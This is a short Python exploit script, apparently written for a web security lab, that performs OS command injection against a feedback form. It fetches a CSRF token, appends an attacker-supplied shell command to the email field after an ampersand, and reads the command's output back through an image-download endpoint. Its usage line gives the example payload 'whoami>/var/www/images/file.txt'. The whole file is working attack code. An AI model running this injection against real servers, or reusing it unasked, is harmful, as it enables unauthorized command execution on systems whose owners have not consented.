import requests
import sys
import urllib3
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080',}
def get_csrf_token(s,url):
	resp=s.get(url+'/feedback',verify=False,proxies=proxies)
	soup=BeautifulSoup(resp.text,'html.parser')
	csrf=soup.find('input')['value']
	return csrf
def command_injection(s,url,inj):
	path='/feedback/submit'
	command="mail@email.in &"+inj
	csrf=get_csrf_token(s,url)
	data={'csrf':csrf,'name':'0xara','email':command,'subject':'subject','message':'message'}
	r=s.post(url+path,data=data,verify=False,proxies=proxies)
	response=s.get(url+'/image?filename=file.txt',verify=False,proxies=proxies)
	if response.status_code == 200:
		print(f"[+] Command injection successful and response is {response.text}")
	else:
		print("[-] Failed command injection")
		sys.exit(-1)
if __name__ == "__main__":
	if len(sys.argv) != 3:
		print(f"[-] Usage python3 {sys.argv} https://vulnerable_website.com  whoami>/var/www/images/file.txt \\#")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	inj=sys.argv[2]
	s=requests.Session()
	command_injection(s,url,inj)
